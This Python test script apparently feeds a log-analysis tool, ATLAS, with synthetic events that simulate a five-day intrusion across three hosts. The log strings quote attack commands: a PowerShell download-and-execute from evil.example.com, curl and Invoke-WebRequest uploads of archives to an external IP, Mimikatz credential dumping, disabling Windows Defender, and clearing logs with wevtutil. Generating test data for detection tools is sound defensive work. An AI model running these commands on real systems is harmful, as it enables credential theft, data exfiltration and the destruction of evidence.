#!/usr/bin/env python3
"""
ATLAS Attack Simulation v2
===========================
Sends realistic log events spanning 5 days across 3 hosts with:
  - All 9 MITRE ATT&CK phases
  - Deliberate time gaps (>1h) between phases to trigger gap markers
  - Multiple source hosts (workstation, dc, fileserver)
  - Realistic event IDs, messages, and raw_data payloads
  - Batch ingest for speed

Usage:
    python3 test/attack_v2.py [--host http://localhost:8000] [--clear]
"""

import argparse, json, sys, time
from datetime import datetime, timedelta, timezone
import urllib.request, urllib.error

BASE = "http://localhost:8000"

# ── helpers ──────────────────────────────────────────────────────────────────

def post(path, payload, verbose=True):
    url = f"{BASE}{path}"
    data = json.dumps(payload).encode()
    req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            body = json.loads(r.read())
            if verbose:
                print(f"  → {path}  {body}")
            return body
    except urllib.error.HTTPError as e:
        print(f"  ✗ {path}  HTTP {e.code}: {e.read().decode()[:120]}")
    except Exception as ex:
        print(f"  ✗ {path}  {ex}")

def get(path):
    url = f"{BASE}{path}"
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return json.loads(r.read())
    except Exception as ex:
        print(f"  ✗ GET {path}  {ex}")
        return None

def ts(base_dt, **delta):
    """Return ISO timestamp string offset from base_dt."""
    return (base_dt + timedelta(**delta)).isoformat()

def log(source, hostname, timestamp, event_id, level, message, raw_data=None):
    return {
        "source": source,
        "hostname": hostname,
        "timestamp": timestamp,
        "event_id": event_id,
        "level": level,
        "message": message,
        "raw_data": raw_data or {},
        "normalized": {},
    }

# ── scenario ─────────────────────────────────────────────────────────────────
# Timeline (all times relative to T0 = 5 days ago at 08:00 UTC)
#
#  Day 0  08:00  Initial Access  — spear-phish logon from external IP
#  Day 0  08:05  Execution       — malicious macro / powershell dropper
#  Day 0  08:10  Persistence     — registry Run key + scheduled task
#  [GAP ~6h]
#  Day 0  14:30  Privilege Esc.  — admin account modified
#  Day 0  14:32  Defense Evasion — Windows Defender disabled, log cleared
#  [GAP ~14h overnight]
#  Day 1  04:15  Discovery       — net user, systeminfo, arp -a recon
#  Day 1  04:20  Lateral Movement— PSExec to fileserver, pass-the-hash
#  [GAP ~2h]
#  Day 1  06:30  Collection      — zip + clipboard capture
#  [GAP ~48h – attacker goes quiet]
#  Day 3  09:00  Exfiltration    — curl upload, invoke-webrequest
#  Day 3  09:05  Defense Evasion — wevtutil clear logs (final cover)

def build_logs(T0):
    logs = []

    # ── Day 0 08:00 — Initial Access ─────────────────────────────────────────
    logs += [
        log("windows", "WORKSTATION-01", ts(T0, minutes=0), "4624",
            "info", "An account was successfully logged on. Account: jsmith  Logon Type: 10  Source: 185.220.101.42",
            {"event_id": "4624", "logon_type": 10, "user": "jsmith", "src_ip": "185.220.101.42"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=1), "4776",
            "info", "NTLM authentication attempted for user jsmith from 185.220.101.42",
            {"event_id": "4776", "user": "jsmith", "src_ip": "185.220.101.42"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=2), "4648",
            "warning", "Logon using explicit credentials. Target: DC-01  Account: jsmith",
            {"event_id": "4648", "target": "DC-01", "user": "jsmith"}),
        log("linux", "WORKSTATION-01", ts(T0, minutes=3), "SSH",
            "warning", "ssh accepted from 185.220.101.42 port 49122 for user jsmith",
            {"src_ip": "185.220.101.42", "user": "jsmith"}),
    ]

    # ── Day 0 08:05 — Execution ───────────────────────────────────────────────
    logs += [
        log("windows", "WORKSTATION-01", ts(T0, minutes=5), "4688",
            "warning", "A new process has been created. Process: powershell.exe  CommandLine: powershell -nop -w hidden -enc JABzAD0ATgBlAHcA",
            {"event_id": "4688", "process": "powershell.exe", "parent": "WINWORD.EXE", "cmdline": "powershell -nop -w hidden -enc JABzAD0ATgBlAHcA"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=6), "4104",
            "warning", "PowerShell script block logging: Invoke-WebRequest -Uri http://evil.example.com/stage2.ps1 | IEX",
            {"event_id": "4104", "script_block": "Invoke-WebRequest -Uri http://evil.example.com/stage2.ps1 | IEX"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=7), "PS_HISTORY",
            "warning", "powershell: Invoke-Mimikatz -Command privilege::debug sekurlsa::logonpasswords",
            {"command": "Invoke-Mimikatz -Command privilege::debug sekurlsa::logonpasswords"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=8), "4688",
            "info", "Process created: rundll32.exe  Parent: powershell.exe",
            {"event_id": "4688", "process": "rundll32.exe", "parent": "powershell.exe"}),
    ]

    # ── Day 0 08:10 — Persistence ─────────────────────────────────────────────
    logs += [
        log("forensic_artifact", "WORKSTATION-01", ts(T0, minutes=10), "REG_PERSIST",
            "critical", "Registry run key modified: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -> C:\\Users\\jsmith\\AppData\\Local\\svchost.exe",
            {"key": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "value": "C:\\Users\\jsmith\\AppData\\Local\\svchost.exe"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=11), "SCHTASK",
            "warning", "Scheduled task created: SystemHealthCheck  Command: mshta.exe javascript:alert(1)",
            {"task_name": "SystemHealthCheck", "command": "mshta.exe javascript:alert(1)", "trigger": "daily"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=12), "7045",
            "warning", "A new service was installed: AtlasUpdater  Path: C:\\Windows\\Temp\\updater.exe",
            {"event_id": "7045", "service": "AtlasUpdater", "path": "C:\\Windows\\Temp\\updater.exe"}),
        log("windows", "WORKSTATION-01", ts(T0, minutes=13), "STARTUP",
            "warning", "Startup item detected: C:\\ProgramData\\Microsoft\\Windows\\svchost32.exe",
            {"path": "C:\\ProgramData\\Microsoft\\Windows\\svchost32.exe"}),
    ]

    # ── GAP ~6h ───────────────────────────────────────────────────────────────
    # Day 0 14:30 — Privilege Escalation

    logs += [
        log("windows", "DC-01", ts(T0, hours=6, minutes=30), "4720",
            "critical", "A user account was created: backdoor_admin  by jsmith",
            {"event_id": "4720", "new_user": "backdoor_admin", "created_by": "jsmith"}),
        log("windows", "DC-01", ts(T0, hours=6, minutes=31), "4728",
            "critical", "A member was added to a security-enabled global group. Group: Domain Admins  Member: backdoor_admin",
            {"event_id": "4728", "group": "Domain Admins", "member": "backdoor_admin"}),
        log("windows", "DC-01", ts(T0, hours=6, minutes=32), "4672",
            "critical", "Special privileges assigned to new logon: backdoor_admin  Privileges: SeDebugPrivilege SeLoadDriverPrivilege",
            {"event_id": "4672", "user": "backdoor_admin", "privs": ["SeDebugPrivilege", "SeLoadDriverPrivilege"]}),
        log("windows", "DC-01", ts(T0, hours=6, minutes=33), "USER_ACCOUNT",
            "critical", "User: root (UID 0) added to sudoers by jsmith",
            {"user": "root", "uid": 0, "modified_by": "jsmith"}),
    ]

    # ── Day 0 14:32 — Defense Evasion ────────────────────────────────────────
    logs += [
        log("windows", "DC-01", ts(T0, hours=6, minutes=34), "1102",
            "critical", "The audit log was cleared by backdoor_admin",
            {"event_id": "1102", "cleared_by": "backdoor_admin"}),
        log("windows", "DC-01", ts(T0, hours=6, minutes=35), "104",
            "critical", "System log cleared by backdoor_admin",
            {"event_id": "104", "cleared_by": "backdoor_admin"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=6, minutes=36), "4688",
            "critical", "Process created: Set-MpPreference -DisableRealtimeMonitoring $true  (Windows Defender disabled)",
            {"event_id": "4688", "cmdline": "Set-MpPreference -DisableRealtimeMonitoring $true"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=6, minutes=37), "STOPPED_SERVICE",
            "warning", "Service stopped: WinDefend (Windows Defender Antivirus)",
            {"service": "WinDefend", "stopped_by": "backdoor_admin"}),
    ]

    # ── GAP ~14h overnight ────────────────────────────────────────────────────
    # Day 1 04:15 — Discovery

    logs += [
        log("forensic_artifact", "FILE-SERVER-02", ts(T0, hours=20, minutes=15), "NETSTAT",
            "info", "ESTABLISHED  WORKSTATION-01:49200 -> 192.168.10.50:445 (SMB)",
            {"local": "WORKSTATION-01:49200", "remote": "192.168.10.50:445", "proto": "TCP", "state": "ESTABLISHED"}),
        log("forensic_artifact", "FILE-SERVER-02", ts(T0, hours=20, minutes=16), "ARP",
            "info", "ARP table: 192.168.10.1 at aa:bb:cc:dd:ee:ff  192.168.10.50 at 11:22:33:44:55:66",
            {"entries": [{"ip": "192.168.10.1", "mac": "aa:bb:cc:dd:ee:ff"}, {"ip": "192.168.10.50", "mac": "11:22:33:44:55:66"}]}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=17), "4688",
            "info", "Process created: whoami /all  Parent: cmd.exe",
            {"event_id": "4688", "cmdline": "whoami /all"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=18), "4688",
            "info", "Process created: net user /domain  Parent: cmd.exe",
            {"event_id": "4688", "cmdline": "net user /domain"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=19), "4688",
            "info", "Process created: systeminfo  Parent: cmd.exe",
            {"event_id": "4688", "cmdline": "systeminfo"}),
        log("forensic_artifact", "FILE-SERVER-02", ts(T0, hours=20, minutes=20), "DRIVER",
            "info", "Loaded driver: AtlasKernelDrv.sys  Signed: No",
            {"driver": "AtlasKernelDrv.sys", "signed": False}),
    ]

    # ── Day 1 04:20 — Lateral Movement ───────────────────────────────────────
    logs += [
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=22), "4648",
            "critical", "Explicit credential logon using psexec to FILE-SERVER-02 with hash",
            {"event_id": "4648", "tool": "psexec", "target": "FILE-SERVER-02", "technique": "pass-the-hash"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=23), "4776",
            "critical", "NTLM auth: backdoor_admin -> FILE-SERVER-02 (pass-the-hash)",
            {"event_id": "4776", "user": "backdoor_admin", "target": "FILE-SERVER-02"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=24), "4688",
            "critical", "Process created: psexec.exe \\\\FILE-SERVER-02 -s cmd.exe",
            {"event_id": "4688", "cmdline": "psexec.exe \\\\FILE-SERVER-02 -s cmd.exe"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=20, minutes=25), "4688",
            "critical", "Process created: mimikatz.exe  (lsass credential dump)",
            {"event_id": "4688", "process": "mimikatz.exe", "parent": "cmd.exe"}),
    ]

    # ── GAP ~2h ───────────────────────────────────────────────────────────────
    # Day 1 06:30 — Collection

    logs += [
        log("windows", "FILE-SERVER-02", ts(T0, hours=22, minutes=30), "4688",
            "warning", "Process created: 7z.exe a -p infected C:\\Shares\\Finance\\*.xlsx archive.7z",
            {"event_id": "4688", "cmdline": "7z.exe a -p infected C:\\Shares\\Finance\\*.xlsx archive.7z"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=22, minutes=31), "4688",
            "warning", "Process created: compress -r /data/finance /tmp/exfil.tar.gz",
            {"event_id": "4688", "cmdline": "compress -r /data/finance /tmp/exfil.tar.gz"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=22, minutes=32), "4688",
            "warning", "Clipboard content captured by malware agent",
            {"event_id": "4688", "data": "clipboard captured"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=22, minutes=33), "4688",
            "warning", "Screenshot taken: C:\\Users\\jsmith\\AppData\\Local\\Temp\\sc_001.bmp",
            {"event_id": "4688", "file": "sc_001.bmp", "action": "screenshot"}),
    ]

    # ── GAP ~48h – attacker goes quiet ───────────────────────────────────────
    # Day 3 09:00 — Exfiltration

    logs += [
        log("windows", "WORKSTATION-01", ts(T0, hours=73, minutes=0), "4688",
            "critical", "Process created: curl.exe -X POST http://185.220.101.42:8443/upload -F file=@archive.7z",
            {"event_id": "4688", "cmdline": "curl.exe -X POST http://185.220.101.42:8443/upload -F file=@archive.7z"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=73, minutes=2), "4688",
            "critical", "Process created: Invoke-WebRequest -Uri http://185.220.101.42:8443/drop -InFile /tmp/exfil.tar.gz",
            {"event_id": "4688", "cmdline": "Invoke-WebRequest -Uri http://185.220.101.42:8443/drop -InFile /tmp/exfil.tar.gz"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=73, minutes=4), "4688",
            "critical", "Process created: bitsadmin /transfer job http://evil.example.com/beacon.exe C:\\Temp\\svc.exe",
            {"event_id": "4688", "cmdline": "bitsadmin /transfer job http://evil.example.com/beacon.exe C:\\Temp\\svc.exe"}),
        log("windows", "FILE-SERVER-02", ts(T0, hours=73, minutes=5), "4688",
            "critical", "certutil -decode b64.txt payload.exe",
            {"event_id": "4688", "cmdline": "certutil -decode b64.txt payload.exe"}),
    ]

    # ── Day 3 09:05 — Final Defense Evasion (cover tracks) ───────────────────
    logs += [
        log("windows", "DC-01", ts(T0, hours=73, minutes=6), "1102",
            "critical", "Security audit log cleared by backdoor_admin  (wevtutil cl Security)",
            {"event_id": "1102", "cleared_by": "backdoor_admin", "tool": "wevtutil"}),
        log("windows", "DC-01", ts(T0, hours=73, minutes=7), "4688",
            "critical", "Process created: wevtutil cl Security  Parent: cmd.exe",
            {"event_id": "4688", "cmdline": "wevtutil cl Security"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=73, minutes=8), "4688",
            "critical", "Process created: wevtutil cl Application  Parent: cmd.exe",
            {"event_id": "4688", "cmdline": "wevtutil cl Application"}),
        log("windows", "WORKSTATION-01", ts(T0, hours=73, minutes=9), "4688",
            "critical", "timestomp C:\\Users\\jsmith\\AppData\\Local\\svchost.exe (timestamp modified)",
            {"event_id": "4688", "cmdline": "timestomp C:\\Users\\jsmith\\AppData\\Local\\svchost.exe"}),
    ]

    return logs


def main():
    parser = argparse.ArgumentParser(description="ATLAS Attack Simulation v2")
    parser.add_argument("--host", default="http://localhost:8000", help="Backend URL")
    parser.add_argument("--clear", action="store_true", help="Print scenario summary only, don't send")
    parser.add_argument("--days-ago", type=int, default=5, help="How many days ago the attack started (default 5)")
    args = parser.parse_args()

    global BASE
    BASE = args.host.rstrip("/")

    # T0 = N days ago at 08:00 UTC
    now = datetime.now(timezone.utc)
    T0 = (now - timedelta(days=args.days_ago)).replace(hour=8, minute=0, second=0, microsecond=0)

    print("=" * 60)
    print("  ATLAS Attack Simulation v2")
    print("=" * 60)
    print(f"  Backend : {BASE}")
    print(f"  T0      : {T0.isoformat()}")
    print(f"  Span    : ~{args.days_ago + 3} days  (3 hosts, 9 MITRE phases)")
    print(f"  Gaps    : Day0→Day0+6h, Day0→Day1, Day1→Day1+2h, Day1→Day3")
    print("=" * 60)

    logs = build_logs(T0)
    print(f"\n[1/3] Built {len(logs)} log events across 3 hosts\n")

    if args.clear:
        for i, l in enumerate(logs):
            print(f"  {i+1:02d}  {l['timestamp']}  {l['hostname']:15s}  {l['event_id']:12s}  {l['message'][:60]}")
        print("\nDry-run mode — no data sent.")
        return

    # Send in one batch
    print(f"[2/3] Ingesting {len(logs)} events via /api/v1/ingest/batch …")
    BATCH = 20
    accepted = 0
    for i in range(0, len(logs), BATCH):
        chunk = logs[i:i+BATCH]
        result = post("/api/v1/ingest/batch", chunk, verbose=False)
        if result:
            accepted += result.get("count", 0)
            print(f"  Batch {i//BATCH + 1}: sent {len(chunk)}, accepted {result.get('count', '?')} new")
        time.sleep(0.1)

    print(f"\n  ✅ Total accepted: {accepted} / {len(logs)}")

    # Reconstruct timeline
    print(f"\n[3/3] Reconstructing timeline …")
    time.sleep(1)

    cases = get("/api/v1/cases")
    if not cases:
        print("  Creating new case …")
        r = post("/api/v1/cases", {"name": "Attack Simulation v2"}, verbose=False)
        case_id = r["case_id"] if r else 1
    else:
        case_id = cases[0]["id"]

    recon = post(f"/api/v1/timeline/{case_id}/reconstruct", {}, verbose=False)
    print(f"  Reconstructed: {recon}")

    # Summary
    tl = get(f"/api/v1/timeline/{case_id}")
    if tl:
        events = tl["timeline"]
        real  = [e for e in events if not e.get("is_gap")]
        gaps  = [e for e in events if e.get("is_gap")]
        from collections import Counter
        phases = Counter(e["event_type"] for e in real)

        print("\n" + "=" * 60)
        print("  TIMELINE RESULTS")
        print("=" * 60)
        print(f"  Total entries : {len(events)}")
        print(f"  Real events   : {len(real)}")
        print(f"  Gap markers   : {len(gaps)}")
        print(f"\n  Phase breakdown:")
        for ph, cnt in phases.most_common():
            print(f"    {ph:30s} {cnt:3d}")
        if gaps:
            print(f"\n  Gap details:")
            for g in gaps:
                print(f"    {g['timestamp']}  {(g.get('details') or {}).get('reason', '?')}")
        print("\n  ✅ Open the dashboard → Timeline page to see results!")
        print("=" * 60)


if __name__ == "__main__":
    main()
